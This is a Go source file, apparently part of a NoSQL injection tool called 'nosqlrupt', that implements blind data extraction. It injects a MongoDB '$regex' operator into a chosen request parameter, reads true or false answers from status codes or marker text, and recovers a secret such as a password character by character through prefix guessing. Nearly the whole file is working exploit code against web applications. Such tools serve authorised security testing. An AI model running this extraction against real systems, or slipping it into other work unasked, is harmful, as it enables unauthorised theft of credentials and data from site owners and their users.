package extract

import (
	"fmt"
	"regexp"
	"strings"

	"github.com/fecailabs/nosqlrupt/internal/httpx"
	"github.com/fecailabs/nosqlrupt/internal/inject"
)

type Options struct {
	Param       string
	Method      string
	Charset     string
	TrueStatus  int
	FalseStatus int
	TrueMarker  string
	FalseMarker string
	MaxChars    int
}

type Result struct {
	Secret   string   `json:"secret"`
	Requests int      `json:"requests"`
	Log      []string `json:"log"`
}

func ExpandCharset(name string) string {
	presets := map[string]string{
		"lower":       "abcdefghijklmnopqrstuvwxyz",
		"upper":       "ABCDEFGHIJKLMNOPQRSTUVWXYZ",
		"digits":      "0123456789",
		"lowerdigits": "abcdefghijklmnopqrstuvwxyz0123456789",
		"alpha":       "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ",
		"all":         "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-+.@#$%&*!?/",
	}
	if preset, ok := presets[name]; ok {
		return preset
	}
	return name
}

func Run(client *httpx.Client, target, body, contentType string, form bool, options Options) (Result, error) {
	if options.Param == "" {
		return Result{}, fmt.Errorf("extraction needs one param")
	}
	if options.TrueStatus == 0 && options.TrueMarker == "" {
		return Result{}, fmt.Errorf("true signal missing: set true-status or true-marker")
	}
	if options.FalseStatus == 0 && options.FalseMarker == "" {
		return Result{}, fmt.Errorf("false signal missing: set false-status or false-marker")
	}
	if options.MaxChars <= 0 {
		options.MaxChars = 64
	}
	charset := options.Charset
	if charset == "" {
		charset = "abcdefghijklmnopqrstuvwxyz0123456789"
	}
	requests := 0
	classify := func(pattern string) (bool, error) {
		requests++
		return probe(client, target, body, contentType, form, options, pattern)
	}

	sanityAny, err := classify(".*")
	if err != nil {
		return Result{}, fmt.Errorf("sanity probe failed: %w", err)
	}
	if !sanityAny {
		return Result{}, fmt.Errorf("match-anything probe returned false: signals indistinguishable")
	}
	sanityNever, err := classify("~~~nosqlrupt-never~~~")
	if err != nil {
		return Result{}, fmt.Errorf("sanity probe failed: %w", err)
	}
	if sanityNever {
		return Result{}, fmt.Errorf("impossible probe returned true: signals indistinguishable")
	}

	var log []string
	known := ""
	for len(known) < options.MaxChars {
		found := false
		for _, char := range charset {
			candidate := known + string(char)
			pattern := "^" + regexp.QuoteMeta(candidate)
			matched, err := classify(pattern)
			if err != nil {
				return Result{Secret: known, Requests: requests, Log: log}, fmt.Errorf("probe %s: %w", pattern, err)
			}
			if matched {
				known = candidate
				log = append(log, fmt.Sprintf("char %d recovered (requests %d)", len(known), requests))
				found = true
				break
			}
		}
		if !found {
			break
		}
	}
	if known != "" {
		confirmed, err := classify("^" + regexp.QuoteMeta(known) + "$")
		if err != nil {
			log = append(log, "final confirmation errored")
		} else if confirmed {
			log = append(log, "final confirmation ok")
		} else {
			log = append(log, "final confirmation failed: secret may be a prefix")
		}
	}
	return Result{Secret: known, Requests: requests, Log: log}, nil
}

func probe(client *httpx.Client, target, body, contentType string, form bool, options Options, pattern string) (bool, error) {
	var payloadBody, payloadTarget string
	if form {
		encoded, err := inject.FormApply(body, options.Param, "$regex", pattern)
		if err != nil {
			return false, err
		}
		payloadBody = encoded
		payloadTarget = target
	} else {
		encoded, err := inject.Apply(body, options.Param, map[string]any{"$regex": pattern})
		if err != nil {
			return false, err
		}
		payloadBody = encoded
		payloadTarget = target
	}
	response, err := client.Send(options.Method, payloadTarget, payloadBody, contentType)
	if err != nil {
		return false, err
	}
	return classifyResponse(response, options)
}

func classifyResponse(response *httpx.Response, options Options) (bool, error) {
	markerIn := func(marker string) bool {
		return marker != "" && strings.Contains(response.Body, marker)
	}
	if options.TrueStatus != 0 && response.Status == options.TrueStatus {
		return true, nil
	}
	if options.TrueStatus == 0 && markerIn(options.TrueMarker) {
		return true, nil
	}
	if options.FalseStatus != 0 && response.Status == options.FalseStatus {
		return false, nil
	}
	if options.FalseStatus == 0 && markerIn(options.FalseMarker) {
		return false, nil
	}
	return false, fmt.Errorf("ambiguous response with status %d", response.Status)
}
